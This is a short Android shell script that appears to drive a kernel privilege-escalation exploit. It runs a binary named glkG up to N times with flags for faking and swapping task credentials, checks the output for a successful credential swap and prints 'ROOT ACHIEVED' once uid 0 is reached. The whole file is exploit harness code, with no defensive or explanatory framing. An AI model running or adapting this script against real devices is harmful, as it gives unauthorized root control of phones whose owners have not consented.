#!/system/bin/sh
# Try the cred swap N times; report the witness uid each round.
N=${1:-3}
i=0
while [ $i -lt $N ]; do
  i=$((i + 1))
  out=$(GLK_WITNESS_REPORT=1 GLK_CRED_FAKE=1 GLK_CLEAN=1 GLK_OWNER_ZERO=1 \
        GLK_RELEASE_PIPE=1 GLK_FAKE_TOP=1 GLK_ONE_CALL=1 GLK_NO_FALLBACK=1 \
        GLK_TASK_OWNER=1 GLK_ONE_SHOT=1 GLK_DRIVE=1 GLK_ARM_CHILD=1 \
        GLK_PARENT_PAGE_OFF=1080 GLK_TARGET_TASK_CRED=1 \
        timeout 60 ./glkG --load-prebuilt-profile ./profile.bin 2>&1)
  uid=$(echo "$out" | grep -o 'witness uid=[0-9]*' | head -1)
  ok=$(echo "$out" | grep -c 'CRED SWAP OK')
  echo "run $i: ${uid:-<no report>} swap_ok=$ok"
  if [ "$ok" -gt 0 ]; then
    echo "ROOT ACHIEVED"
    exit 0
  fi
done
